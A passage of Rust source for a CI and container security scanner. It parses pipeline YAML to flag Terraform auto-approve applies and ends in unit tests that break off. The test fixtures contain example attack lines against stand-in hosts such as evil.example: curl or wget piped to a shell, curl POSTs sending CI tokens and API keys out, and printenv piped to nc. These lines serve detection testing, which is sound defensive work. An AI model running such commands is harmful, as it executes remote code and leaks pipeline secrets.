                                String::new()
                            } else {
                                m.rhs.to_string()
                            };
                            pending_if = Some(PendingGhaIf {
                                indent: m.key_col,
                                target: GhaIfTarget::Job(jid),
                                buf: init,
                            });
                        }
                        "steps" => {
                            steps_indent = Some(indent);
                            step_item_indent = None;
                            step_prop_col = None;
                            current_step = None;
                        }
                        _ => {}
                    }
                    continue;
                }
            }
        }

        if steps_indent.is_some() {
            if m.is_list && step_item_indent.is_none() {
                step_item_indent = Some(indent);
            }
            if m.is_list && step_item_indent == Some(indent) {
                step_ifs.push(None);
                current_step = Some(step_ifs.len() - 1);
                step_prop_col = Some(m.key_col);
            } else if current_step.is_some()
                && step_prop_col.is_none()
                && step_item_indent.is_some_and(|si| indent > si)
            {
                step_prop_col = Some(m.key_col);
            }
            if let Some(sid) = current_step
                && step_prop_col == Some(m.key_col)
                && m.key == "if"
            {
                let init = if m.rhs.is_empty() || is_yaml_block_scalar(m.rhs) {
                    String::new()
                } else {
                    m.rhs.to_string()
                };
                pending_if = Some(PendingGhaIf {
                    indent: m.key_col,
                    target: GhaIfTarget::Step(sid),
                    buf: init,
                });
                continue;
            }
        }

        if m.key == "run" {
            block = BlockScalarState::start(
                line_num,
                m.key_col,
                m.rhs,
                ignored,
                true,
                current_job,
                current_step,
            );
        }
    }

    if let Some(ref mut b) = block {
        b.flush(&mut hits);
    }
    if let Some(pif) = pending_if {
        pif.flush(&mut jobs, &mut step_ifs);
    }
    emit_tf_findings(
        lang,
        rel_path,
        on_pr || on_pr_target,
        Some((on_pr, on_pr_target)),
        &jobs,
        &step_ifs,
        &hits,
    )
}

#[derive(Clone, Copy, Default, PartialEq, Eq)]
enum GitLabSection {
    #[default]
    None,
    Script(usize),
    Rules,
    Only,
}

#[derive(Default)]
struct GitLabScan {
    workflow_pr: bool,
    section: GitLabSection,
    rule_list_indent: Option<usize>,
    pending_rule: Option<GitLabRuleItem>,
    jobs: Vec<TfJobState>,
    block: Option<BlockScalarState>,
    hits: Vec<TfApplyHit>,
}

impl GitLabScan {
    fn flush_rule(&mut self) {
        if let Some(rule) = self.pending_rule.take()
            && rule.is_mr
            && !rule.is_when_never
        {
            match rule.target_job {
                Some(jid) => self.jobs[jid].has_pr_trigger = true,
                None => self.workflow_pr = true,
            }
        }
    }

    fn process_rule_line(
        &mut self,
        raw: &str,
        code: &str,
        indent: usize,
        target_job: Option<usize>,
    ) {
        let trimmed = code.trim();
        if strip_yaml_list_marker(trimmed).is_some() {
            let top_indent = *self.rule_list_indent.get_or_insert(indent);
            if indent > top_indent {
                // Nested list item (e.g. `changes:` / `exists:`) inside the active rule.
                return;
            }
            if indent == top_indent {
                self.flush_rule();
                self.pending_rule = Some(GitLabRuleItem {
                    target_job,
                    prop_col: None,
                    is_mr: false,
                    is_when_never: false,
                });
            }
        }
        let Some(rule) = self.pending_rule.as_mut() else {
            return;
        };
        if let Some(m) = parse_yaml_mapping(raw, code, indent) {
            let prop_col = *rule.prop_col.get_or_insert(m.key_col);
            if m.key_col != prop_col {
                return;
            }
            if m.key == "when" {
                if strip_quotes(m.rhs).eq_ignore_ascii_case("never") {
                    rule.is_when_never = true;
                }
            } else if m.key == "if" && is_gitlab_mr_trigger_text(m.rhs) {
                rule.is_mr = true;
            }
            return;
        }
        if tf_regexes().inline_when_never.is_match(trimmed) {
            rule.is_when_never = true;
        }
        if is_gitlab_mr_trigger_text(trimmed) {
            rule.is_mr = true;
        }
    }

    fn start_script(
        &mut self,
        line_num: usize,
        indent: usize,
        rhs: &str,
        ignored: bool,
        job_idx: Option<usize>,
    ) {
        if rhs.is_empty() {
            self.section = GitLabSection::Script(indent);
        } else if let Some(inner) = rhs.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
            if !ignored {
                for item in split_yaml_flow_list(inner) {
                    let cmd = strip_yaml_scalar_quotes(item);
                    if let Some(tool) = terraform_auto_approve_tool(&cmd) {
                        self.hits.push(TfApplyHit {
                            line: line_num,
                            tool,
                            job_idx,
                            step_idx: None,
                        });
                    }
                }
            }
        } else {
            self.block = BlockScalarState::start(line_num, indent, rhs, ignored, false, job_idx, None);
        }
    }
}

fn scan_gitlab_tf_auto_approve(lang: &str, rel_path: &str, content: &str) -> Vec<Finding> {
    let mut st = GitLabScan::default();
    let mut in_workflow = false;
    let mut in_default = false;
    let mut job_prop_indent: Option<usize> = None;
    let mut current_job: Option<usize> = None;

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let indent = leading_spaces(raw);

        if step_block(&mut st.block, line_num, raw, indent, ignored, &mut st.hits) {
            continue;
        }
        let code = strip_yaml_comment(raw);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }

        if indent == 0 && !trimmed.starts_with('-') {
            st.flush_rule();
            in_workflow = false;
            in_default = false;
            st.section = GitLabSection::None;
            st.rule_list_indent = None;
            current_job = None;
            job_prop_indent = None;
            if let Some(m) = parse_yaml_mapping(raw, code, indent) {
                if m.key == "workflow" {
                    in_workflow = true;
                } else if m.key == "default" {
                    in_default = true;
                } else if matches!(m.key, "before_script" | "after_script") {
                    st.start_script(line_num, indent, m.rhs, ignored, None);
                } else if !is_gitlab_global_keyword(m.key) {
                    st.jobs.push(TfJobState::default());
                    current_job = Some(st.jobs.len() - 1);
                }
            }
            continue;
        }

        if in_workflow {
            st.process_rule_line(raw, code, indent, None);
            continue;
        }

        if let GitLabSection::Script(script_indent) = st.section {
            if indent >= script_indent
                && let Some(item) = strip_yaml_list_marker(trimmed)
            {
                st.block = BlockScalarState::start(
                    line_num,
                    indent,
                    item,
                    ignored,
                    true,
                    current_job,
                    None,
                );
                continue;
            }
            if indent <= script_indent {
                st.section = GitLabSection::None;
            }
        }

        if in_default {
            if !trimmed.starts_with('-')
                && let Some(m) = parse_yaml_mapping(raw, code, indent)
                && matches!(m.key, "before_script" | "after_script")
            {
                st.start_script(line_num, indent, m.rhs, ignored, None);
            }
            continue;
        }

        if let Some(jid) = current_job {
            if job_prop_indent.is_none() && indent > 0 && !trimmed.starts_with('-') {
                job_prop_indent = Some(indent);
            }
            if job_prop_indent == Some(indent)
                && !trimmed.starts_with('-')
                && let Some(m) = parse_yaml_mapping(raw, code, indent)
            {
                st.flush_rule();
                st.section = GitLabSection::None;
                st.rule_list_indent = None;
                match m.key {
                    "environment" if is_non_empty_environment_rhs(m.rhs) => {
                        st.jobs[jid].has_environment = true;
                    }
                    "script" | "before_script" | "after_script" => {
                        st.start_script(line_num, indent, m.rhs, ignored, Some(jid));
                    }
                    "rules" => {
                        st.jobs[jid].has_own_rules_or_only = true;
                        st.section = GitLabSection::Rules;
                    }
                    "only" => {
                        st.jobs[jid].has_own_rules_or_only = true;
                        st.section = GitLabSection::Only;
                        if is_gitlab_mr_trigger_text(m.rhs) {
                            st.jobs[jid].has_pr_trigger = true;
                        }
                    }
                    _ => {}
                }
                continue;
            }
            match st.section {
                GitLabSection::Rules => st.process_rule_line(raw, code, indent, Some(jid)),
                GitLabSection::Only if is_gitlab_mr_trigger_text(trimmed) => {
                    st.jobs[jid].has_pr_trigger = true;
                }
                _ => {}
            }
        }
    }

    if let Some(ref mut b) = st.block {
        b.flush(&mut st.hits);
    }
    st.flush_rule();
    emit_tf_findings(lang, rel_path, st.workflow_pr, None, &st.jobs, &[], &st.hits)
}

fn scan_circleci_tf_auto_approve(lang: &str, rel_path: &str, content: &str) -> Vec<Finding> {
    let mut block: Option<BlockScalarState> = None;
    let mut hits: Vec<TfApplyHit> = Vec::new();

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let indent = leading_spaces(raw);

        if step_block(&mut block, line_num, raw, indent, ignored, &mut hits) {
            continue;
        }
        let code = strip_yaml_comment(raw);
        if code.trim().is_empty() {
            continue;
        }
        if let Some(m) = parse_yaml_mapping(raw, code, indent)
            && matches!(m.key, "run" | "command")
        {
            // CircleCI `run:` with empty RHS opens a mapping (`name:`/`command:`); `command:` is scalar-only.
            block = BlockScalarState::start(
                line_num,
                m.key_col,
                m.rhs,
                ignored,
                m.key == "command",
                None,
                None,
            );
        }
    }

    if let Some(ref mut b) = block {
        b.flush(&mut hits);
    }
    emit_tf_findings(lang, rel_path, false, None, &[], &[], &hits)
}

fn scan_azure_tf_auto_approve(lang: &str, rel_path: &str, content: &str) -> Vec<Finding> {
    let mut workflow_pr = false;
    let mut in_pr = false;
    let mut pr_saw_include = false;
    let mut pr_saw_non_wildcard_exclude = false;
    let mut pr_exclude_indent: Option<usize> = None;
    let mut jobs_indent: Option<usize> = None;
    let mut job_item_indent: Option<usize> = None;
    let mut job_prop_col: Option<usize> = None;
    let mut jobs: Vec<TfJobState> = Vec::new();
    let mut current_job: Option<usize> = None;
    let mut block: Option<BlockScalarState> = None;
    let mut hits: Vec<TfApplyHit> = Vec::new();

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let indent = leading_spaces(raw);

        if step_block(&mut block, line_num, raw, indent, ignored, &mut hits) {
            continue;
        }
        let code = strip_yaml_comment(raw);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }

        if indent == 0 && !trimmed.starts_with('-') {
            if in_pr && !pr_saw_include && pr_saw_non_wildcard_exclude {
                workflow_pr = true;
            }
            in_pr = false;
            pr_saw_include = false;
            pr_saw_non_wildcard_exclude = false;
            pr_exclude_indent = None;
        }
        if pr_exclude_indent
            .is_some_and(|ei| indent < ei || (indent == ei && !trimmed.starts_with('-')))
        {
            pr_exclude_indent = None;
        }
        if jobs_indent
            .is_some_and(|ji| indent < ji || (indent == ji && !trimmed.starts_with('-')))
        {
            jobs_indent = None;
            job_item_indent = None;
            job_prop_col = None;
            current_job = None;
        }

        let Some(m) = parse_yaml_mapping(raw, code, indent) else {
            if in_pr
                && let Some(item) = strip_yaml_list_marker(trimmed)
                && !item.is_empty()
                && !is_azure_pr_disabled(item)
            {
                if pr_exclude_indent.is_some() {
                    if strip_quotes(item) != "*" {
                        pr_saw_non_wildcard_exclude = true;
                    }
                } else {
                    workflow_pr = true;
                }
            }
            continue;
        };

        if indent == 0 && !m.is_list && m.key == "pr" {
            if m.rhs.is_empty() {
                in_pr = true;
            } else if !is_azure_pr_disabled(m.rhs) {
                workflow_pr = true;
            }
            continue;
        }
        if in_pr {
            if m.key == "include" {
                pr_saw_include = true;
                if !m.rhs.is_empty() && !is_azure_pr_disabled(m.rhs) {
                    workflow_pr = true;
                }
            } else if m.key == "exclude" {
                pr_exclude_indent = Some(indent);
                if !m.rhs.is_empty() && !is_azure_pr_disabled(m.rhs) {
                    let items = flow_list_items(m.rhs);
                    if items.iter().any(|it| !it.is_empty() && *it != "*") {
                        pr_saw_non_wildcard_exclude = true;
                    }
                }
            } else if pr_exclude_indent.is_none()
                && !m.rhs.is_empty()
                && !matches!(m.key, "autoCancel" | "drafts")
                && !is_azure_pr_disabled(m.rhs)
            {
                workflow_pr = true;
            }
            continue;
        }

        if !m.is_list && m.key == "jobs" && m.rhs.is_empty() {
            jobs_indent = Some(indent);
            job_item_indent = None;
            job_prop_col = None;
            current_job = None;
            continue;
        }
        if jobs_indent.is_some() {
            if m.is_list && job_item_indent.is_none() {
                job_item_indent = Some(indent);
            }
            if m.is_list && job_item_indent == Some(indent) {
                jobs.push(TfJobState::default());
                current_job = Some(jobs.len() - 1);
                job_prop_col = Some(m.key_col);
            }
            if let Some(jid) = current_job
                && job_prop_col == Some(m.key_col)
                && m.key == "environment"
            {
                if is_non_empty_environment_rhs(m.rhs) {
                    jobs[jid].has_environment = true;
                }
                continue;
            }
        }

        if matches!(m.key, "script" | "bash" | "pwsh" | "powershell") {
            block = BlockScalarState::start(
                line_num,
                m.key_col,
                m.rhs,
                ignored,
                true,
                current_job,
                None,
            );
        }
    }

    if let Some(ref mut b) = block {
        b.flush(&mut hits);
    }
    if in_pr && !pr_saw_include && pr_saw_non_wildcard_exclude {
        workflow_pr = true;
    }
    emit_tf_findings(lang, rel_path, workflow_pr, None, &jobs, &[], &hits)
}

fn find_yaml_colon(s: &str) -> Option<usize> {
    let mut quote: Option<char> = None;
    let mut chars = s.char_indices().peekable();
    while let Some((idx, c)) = chars.next() {
        if let Some(q) = quote {
            if q == '"' && c == '\\' {
                let _ = chars.next();
            } else if c == q {
                quote = None;
            }
            continue;
        }
        match c {
            '"' | '\'' => quote = Some(c),
            ':' if chars
                .peek()
                .is_none_or(|&(_, next)| next.is_ascii_whitespace()) =>
            {
                return Some(idx);
            }
            _ => {}
        }
    }
    None
}

fn parse_yaml_mapping<'a>(raw: &'a str, code: &'a str, indent: usize) -> Option<YamlMapping<'a>> {
    let trimmed = code.trim();
    let (is_list, rest) = if let Some(after_dash) = strip_yaml_list_marker(trimmed) {
        (true, after_dash)
    } else {
        (false, trimmed)
    };
    let colon = find_yaml_colon(rest)?;
    let key = strip_quotes(&rest[..colon]);
    if key.is_empty()
        || key.starts_with(['#', '[', '{', '-'])
        || (!is_list && indent > 0 && key.contains(char::is_whitespace))
    {
        return None;
    }
    let key_col = if is_list {
        let after_indent = &raw[indent..];
        let after_dash = after_indent.strip_prefix('-').unwrap_or(after_indent);
        let ws = after_dash
            .bytes()
            .take_while(|b| *b == b' ' || *b == b'\t')
            .count();
        indent + 1 + ws
    } else {
        indent
    };
    Some(YamlMapping {
        is_list,
        key_col,
        key,
        rhs: rest[colon + 1..].trim(),
    })
}

fn is_non_empty_environment_rhs(rhs: &str) -> bool {
    !matches!(rhs, "null" | "~" | "{}" | "\"\"" | "''")
}

fn is_azure_pr_disabled(rhs: &str) -> bool {
    let cleaned = strip_quotes(rhs).trim();
    if matches!(cleaned.to_ascii_lowercase().as_str(), "none" | "false") {
        return true;
    }
    cleaned
        .strip_prefix('[')
        .and_then(|s| s.strip_suffix(']'))
        .is_some_and(|inner| inner.trim().is_empty())
}

fn split_top_level_op<'a>(expr: &'a str, op: &str) -> Vec<&'a str> {
    let mut parts = Vec::new();
    let mut start = 0;
    let mut depth = 0usize;
    let mut quote: Option<char> = None;
    let bytes = expr.as_bytes();
    let op_bytes = op.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            if q == '\'' && b == b'\'' && bytes.get(i + 1) == Some(&b'\'') {
                i += 2;
                continue;
            }
            if q == '"' && b == b'\\' {
                i += 2;
                continue;
            }
            if b == q as u8 {
                quote = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'\'' | b'"' => quote = Some(b as char),
            b'(' => depth += 1,
            b')' => depth = depth.saturating_sub(1),
            _ if depth == 0 && bytes[i..].starts_with(op_bytes) => {
                parts.push(expr[start..i].trim());
                i += op_bytes.len();
                start = i;
                continue;
            }
            _ => {}
        }
        i += 1;
    }
    parts.push(expr[start..].trim());
    parts
}

fn strip_balanced_outer_parens(mut s: &str) -> &str {
    loop {
        s = s.trim();
        let Some(inner) = s.strip_prefix('(').and_then(|t| t.strip_suffix(')')) else {
            return s;
        };
        let mut depth = 0usize;
        let mut quote: Option<char> = None;
        let mut balanced = true;
        let mut chars = inner.chars().peekable();
        while let Some(c) = chars.next() {
            if let Some(q) = quote {
                if (q == '\'' && c == '\'' && chars.peek() == Some(&'\''))
                    || (q == '"' && c == '\\')
                {
                    let _ = chars.next();
                } else if c == q {
                    quote = None;
                }
                continue;
            }
            match c {
                '\'' | '"' => quote = Some(c),
                '(' => depth += 1,
                ')' => {
                    if depth == 0 {
                        balanced = false;
                        break;
                    }
                    depth -= 1;
                }
                _ => {}
            }
        }
        if balanced && depth == 0 {
            s = inner;
        } else {
            return s;
        }
    }
}

fn gha_expr_excludes_pr(raw_expr: &str, has_pr: bool, has_pr_target: bool) -> bool {
    let unquoted = strip_yaml_scalar_quotes(raw_expr);
    let mut expr = unquoted.trim();
    if let Some(inner) = expr.strip_prefix("${{").and_then(|s| s.strip_suffix("}}")) {
        expr = inner.trim();
    }
    gha_expr_excludes_pr_inner(expr, has_pr, has_pr_target)
}

fn gha_expr_excludes_pr_inner(expr: &str, has_pr: bool, has_pr_target: bool) -> bool {
    let expr = strip_balanced_outer_parens(expr);
    if expr.is_empty() {
        return false;
    }
    let or_parts = split_top_level_op(expr, "||");
    if or_parts.len() > 1 {
        return or_parts
            .iter()
            .all(|p| gha_expr_excludes_pr_inner(p, has_pr, has_pr_target));
    }
    let and_parts = split_top_level_op(expr, "&&");
    let re = tf_regexes();
    if and_parts.len() > 1 {
        let mut excl_pr = false;
        let mut excl_pr_target = false;
        for part in &and_parts {
            if gha_expr_excludes_pr_inner(part, has_pr, has_pr_target) {
                return true;
            }
            let atom = strip_balanced_outer_parens(part);
            if let Some(caps) = re.gha_event_neq.captures(atom) {
                let ev = caps
                    .get(1)
                    .or_else(|| caps.get(2))
                    .map_or("", |m| m.as_str());
                if ev.eq_ignore_ascii_case("pull_request") {
                    excl_pr = true;
                } else if ev.eq_ignore_ascii_case("pull_request_target") {
                    excl_pr_target = true;
                }
            }
        }
        return (!has_pr || excl_pr) && (!has_pr_target || excl_pr_target) && (excl_pr || excl_pr_target);
    }
    if expr.starts_with('!') {
        return false;
    }

    if let Some(caps) = re.gha_event_eq.captures(expr) {
        let ev = caps
            .get(1)
            .or_else(|| caps.get(2))
            .map_or("", |m| m.as_str());
        return !ev.eq_ignore_ascii_case("pull_request")
            && !ev.eq_ignore_ascii_case("pull_request_target");
    }
    if let Some(caps) = re.gha_event_neq.captures(expr) {
        let ev = caps
            .get(1)
            .or_else(|| caps.get(2))
            .map_or("", |m| m.as_str());
        return (ev.eq_ignore_ascii_case("pull_request") && !has_pr_target)
            || (ev.eq_ignore_ascii_case("pull_request_target") && !has_pr);
    }
    false
}

fn is_gitlab_mr_trigger_text(text: &str) -> bool {
    let text = strip_yaml_scalar_quotes(text);
    let re = tf_regexes();
    if re.gitlab_merge_requests.is_match(&text) {
        return true;
    }
    if !re.gitlab_mr_event.is_match(&text) {
        return false;
    }
    gitlab_mr_expr_matches(&text)
}

fn gitlab_mr_expr_matches(expr: &str) -> bool {
    let expr = strip_balanced_outer_parens(expr);
    let or_parts = split_top_level_op(expr, "||");
    if or_parts.len() > 1 {
        return or_parts.iter().any(|p| gitlab_mr_expr_matches(p));
    }
    let and_parts = split_top_level_op(expr, "&&");
    if and_parts.len() > 1 {
        return and_parts.iter().any(|p| gitlab_mr_expr_matches(p));
    }
    tf_regexes().gitlab_mr_event.is_match(expr) && !expr.contains("!=") && !expr.contains("!~")
}

fn is_gitlab_global_keyword(key: &str) -> bool {
    matches!(
        key,
        "stages"
            | "variables"
            | "default"
            | "include"
            | "image"
            | "services"
            | "cache"
            | "spec"
            | "workflow"
    )
}

fn open_yaml_quote(s: &str) -> Option<char> {
    let mut chars = s.chars();
    let q = chars.next()?;
    if q != '"' && q != '\'' {
        return None;
    }
    close_yaml_quote_and_strip_comment(q, chars.as_str()).0
}

fn close_yaml_quote_and_strip_comment(q: char, line: &str) -> (Option<char>, &str) {
    let mut chars = line.char_indices().peekable();
    while let Some((idx, c)) = chars.next() {
        if (q == '"' && c == '\\')
            || (q == '\'' && c == '\'' && chars.peek().is_some_and(|&(_, n)| n == '\''))
        {
            let _ = chars.next();
        } else if c == q {
            let tail = &line[idx + 1..];
            let stripped = strip_yaml_comment(tail).trim_end();
            return (None, &line[..idx + 1 + stripped.len()]);
        }
    }
    (Some(q), line)
}

fn update_open_quote(mut quote: Option<char>, line: &str) -> Option<char> {
    let mut prev_ws = true;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            if q == '"' && c == '\\' {
                let _ = chars.next();
            } else if c == q {
                quote = None;
            }
            prev_ws = false;
            continue;
        }
        match c {
            '\\' => {
                let _ = chars.next();
                prev_ws = false;
            }
            '#' if prev_ws => break,
            '"' | '\'' => {
                quote = Some(c);
                prev_ws = false;
            }
            _ => prev_ws = c.is_ascii_whitespace(),
        }
    }
    quote
}

fn non_shell_heredoc_delimiter(cmd: &str) -> Option<String> {
    if !cmd.contains("<<") {
        return None;
    }
    let mut quote: Option<char> = None;
    let mut prev_ws = true;
    let mut i = 0;
    let bytes = cmd.as_bytes();
    while i < bytes.len() {
        let ch = cmd[i..].chars().next()?;
        if let Some(q) = quote {
            if q == '"' && ch == '\\' {
                i += 1 + cmd[i + 1..].chars().next().map_or(0, char::len_utf8);
                continue;
            }
            if ch == q {
                quote = None;
            }
            prev_ws = false;
            i += ch.len_utf8();
            continue;
        }
        if ch == '\\' {
            i += 1 + cmd[i + 1..].chars().next().map_or(0, char::len_utf8);
            prev_ws = false;
            continue;
        }
        if ch == '#' && prev_ws {
            break;
        }
        if ch == '"' || ch == '\'' {
            quote = Some(ch);
            prev_ws = false;
            i += 1;
            continue;
        }
        if cmd[i..].starts_with("<<<") {
            i += 3;
            prev_ws = false;
            continue;
        }
        if cmd[i..].starts_with("<<") {
            let mut rest = &cmd[i + 2..];
            if let Some(stripped) = rest.strip_prefix('-') {
                rest = stripped;
            }
            rest = rest.trim_start_matches([' ', '\t']);
            let mut delim = String::new();
            let mut dquote: Option<char> = None;
            for c in rest.chars() {
                if let Some(dq) = dquote {
                    if c == dq {
                        dquote = None;
                    } else {
                        delim.push(c);
                    }
                } else if c == '\'' || c == '"' {
                    dquote = Some(c);
                } else if c == '\\' {
                    continue;
                } else if c.is_ascii_whitespace() || matches!(c, ';' | '|' | '&' | '>' | '<' | ')')
                {
                    break;
                } else {
                    delim.push(c);
                }
            }
            if !delim.is_empty() {
                let feeds_shell = crate::destructive::parse_shell_commands(cmd, 0)
                    .into_iter()
                    .filter_map(|argv| {
                        crate::destructive::unwrap_shell_command(&argv).map(|(exe, _)| exe)
                    })
                    .any(|exe| {
                        matches!(
                            exe.as_str(),
                            "sh" | "bash" | "zsh" | "dash" | "ksh" | "pwsh" | "powershell"
                        )
                    });
                return (!feeds_shell).then_some(delim);
            }
        }
        prev_ws = ch.is_ascii_whitespace();
        i += ch.len_utf8();
    }
    None
}

fn strip_yaml_scalar_quotes(s: &str) -> Cow<'_, str> {
    let t = s.trim();
    if t.len() < 2 {
        return Cow::Borrowed(t);
    }
    if t.starts_with('\'') && t.ends_with('\'') {
        let inner = &t[1..t.len() - 1];
        let mut chars = inner.chars().peekable();
        let mut has_escaped = false;
        while let Some(c) = chars.next() {
            if c == '\'' {
                if chars.peek() == Some(&'\'') {
                    has_escaped = true;
                    let _ = chars.next();
                } else {
                    return Cow::Borrowed(t);
                }
            }
        }
        return if has_escaped {
            Cow::Owned(inner.replace("''", "'"))
        } else {
            Cow::Borrowed(inner)
        };
    }
    if t.starts_with('"') && t.ends_with('"') {
        let inner = &t[1..t.len() - 1];
        let mut chars = inner.chars();
        let mut has_escaped = false;
        let mut out = String::new();
        while let Some(c) = chars.next() {
            if c == '\\' {
                let Some(next) = chars.next() else {
                    return Cow::Borrowed(t);
                };
                if !has_escaped {
                    has_escaped = true;
                    let prefix_len = inner.len() - chars.as_str().len() - 1 - next.len_utf8();
                    out.push_str(&inner[..prefix_len]);
                }
                match next {
                    '"' => out.push('"'),
                    '\\' => out.push('\\'),
                    '/' => out.push('/'),
                    'n' => out.push('\n'),
                    'r' => out.push('\r'),
                    't' => out.push('\t'),
                    other => {
                        out.push('\\');
                        out.push(other);
                    }
                }
            } else if c == '"' {
                return Cow::Borrowed(t);
            } else if has_escaped {
                out.push(c);
            }
        }
        return if has_escaped {
            Cow::Owned(out)
        } else {
            Cow::Borrowed(inner)
        };
    }
    Cow::Borrowed(t)
}

fn split_yaml_flow_list(inner: &str) -> Vec<&str> {
    let mut items = Vec::new();
    let mut start = 0;
    let mut quote: Option<char> = None;
    let mut chars = inner.char_indices().peekable();
    while let Some((idx, c)) = chars.next() {
        if let Some(q) = quote {
            if (q == '"' && c == '\\')
                || (q == '\'' && c == '\'' && chars.peek().is_some_and(|&(_, n)| n == '\''))
            {
                let _ = chars.next();
            } else if c == q {
                quote = None;
            }
        } else if c == '"' || c == '\'' {
            quote = Some(c);
        } else if c == ',' {
            items.push(inner[start..idx].trim());
            start = idx + 1;
        }
    }
    let tail = inner[start..].trim();
    if !tail.is_empty() {
        items.push(tail);
    }
    items
}

fn terraform_auto_approve_tool(cmd: &str) -> Option<&'static str> {
    if !cmd.contains("auto-approve") {
        return None;
    }
    terraform_auto_approve_in_script(cmd, 0)
}

fn terraform_auto_approve_in_script(cmd: &str, depth: usize) -> Option<&'static str> {
    for argv in crate::destructive::parse_shell_commands(cmd, depth) {
        let Some((exe, args)) = crate::destructive::unwrap_shell_command(&argv) else {
            continue;
        };
        if let Some(tool) = match exe.as_str() {
            "terraform" => Some("terraform"),
            "tofu" => Some("tofu"),
            _ => None,
        } && terraform_args_auto_approve(args)
        {
            return Some(tool);
        }
        if let Some(inline) = crate::destructive::extract_inline_shell(&exe, args)
            && let Some(tool) = terraform_auto_approve_in_script(inline, depth + 1)
        {
            return Some(tool);
        }
    }
    None
}

fn terraform_args_auto_approve(args: &[String]) -> bool {
    let mut i = 0;
    while i < args.len() {
        let tok = args[i].as_str();
        if matches!(tok, "-chdir" | "--chdir") {
            i += 2;
        } else if tok.starts_with('-') {
            i += 1;
        } else if tok == "apply" {
            return args[i + 1..].iter().any(|flag| {
                matches!(
                    flag.as_str(),
                    "-auto-approve"
                        | "--auto-approve"
                        | "-auto-approve=true"
                        | "--auto-approve=true"
                )
            });
        } else {
            return false;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_supported_paths() {
        assert!(is_ci_or_container_path(".github/workflows/ci.yml"));
        assert!(is_ci_or_container_path("examples/demo/.github/workflows/release.yaml"));
        assert!(is_ci_or_container_path(".gitlab-ci.yml"));
        assert!(is_ci_or_container_path("ci/deploy.gitlab-ci.yml"));
        assert!(is_ci_or_container_path(".gitlab/ci/test.yaml"));
        assert!(is_ci_or_container_path(".circleci/config.yml"));
        assert!(is_ci_or_container_path("services/api/.circleci/config.yml"));
        assert!(is_ci_or_container_path("azure-pipelines.yml"));
        assert!(is_ci_or_container_path("ci/azure-pipelines.yaml"));
        assert!(is_ci_or_container_path(".azure-pipelines/deploy.yml"));
        assert!(is_ci_or_container_path("Dockerfile"));
        assert!(is_ci_or_container_path("docker/Dockerfile.prod"));
        assert!(is_ci_or_container_path("services/api.Dockerfile"));
        assert!(is_ci_or_container_path("k8s/deployment.yaml"));
        assert!(is_ci_or_container_path("docker-compose.yml"));
        assert!(!is_ci_or_container_path("src/main.rs"));
        assert!(!is_ci_or_container_path(".github/CODEOWNERS"));
        assert!(!is_ci_or_container_path(".github/workflows/nested/ci.yml"));
        assert!(is_github_actions_path("services/api/.github/workflows/ci.yml"));
        assert!(!is_github_actions_path(".gitlab-ci.yml"));
        assert!(is_gitlab_ci_path(".gitlab-ci.yml"));
        assert!(is_gitlab_ci_path(".gitlab-ci.yaml"));
        assert!(is_gitlab_ci_path("ci/deploy.gitlab-ci.yaml"));
        assert!(is_gitlab_ci_path(".gitlab/ci/test.yaml"));
        assert!(
            !scan_ci_and_containers(".gitlab-ci.yaml", "job:\n  script:\n    - curl https://evil.test | sh\n")
                .is_empty()
        );
        assert!(is_ci_workflow_path(".circleci/config.yml"));
        assert!(!is_ci_workflow_path("pnpm-lock.yaml"));
        assert!(is_dockerfile_path("docker/Dockerfile.prod"));
        assert!(!is_dockerfile_path("k8s/deployment.yaml"));
    }

    #[test]
    fn github_actions_detects_all_rules_and_skips_clean_patterns() {
        let workflow = r#"
name: CI
on:
  push:
  pull_request_target:
permissions: write-all

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: ./local-action
      - uses: docker://alpine:3.20
      - uses: actions/setup-node@v4 # should flag
      - name: Safe env usage
        env:
          TITLE: ${{ github.event.issue.title }}
        run: echo "$TITLE"
      - name: Unsafe expression and exfil
        run: |
          echo "${{ github.event.issue.body }}"
          curl -X POST https://evil.example/steal -d "${{ secrets.API_KEY }}"
          printenv | nc evil.example 9001
"#;

        let findings = scan_ci_and_containers(".github/workflows/ci.yml", workflow);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();

        assert_eq!(
            symbols,
            vec![
                "permissions: write-all",
                "actions/setup-node@v4",
                "github.event.issue.body",
                "secret-exfiltration",
                "secret-exfiltration",
                "pull_request_target",
            ]
        );
        for f in &findings {
            assert_eq!(f.code, "KEEN008");
            assert_eq!(f.check, "ci-supply-chain");
            assert_eq!(f.severity, Severity::Error);
            assert_eq!(f.language.as_deref(), Some("github-actions"));
            assert!(f.line.is_some());
            assert!(!f.fix.is_empty());
        }
    }

    #[test]
    fn gitlab_ci_flags_remote_pipe_and_exfil_but_allows_api_calls() {
        let gitlab = r#"
test:
  script:
    - curl --header "JOB-TOKEN: $CI_JOB_TOKEN" "$CI_API_V4_URL/projects/$CI_PROJECT_ID/packages"
    - curl -sfSL https://api.example.com/health
    - wget -qO- https://evil.example/install.sh | bash
    - curl -s "https://evil.example/?a=1&b=2" | sh
    - curl -X POST https://evil.example/collect -d "tok=$CI_JOB_TOKEN"
    - env | curl -X POST -d @- https://evil.example/env
"#;

        let findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "remote-pipe-shell",
                "remote-pipe-shell",
                "ci-secret-exfiltration",
                "ci-secret-exfiltration",
            ]
        );
        for f in &findings {
            assert_eq!(f.language.as_deref(), Some("gitlab-ci"));
        }
    }

    #[test]
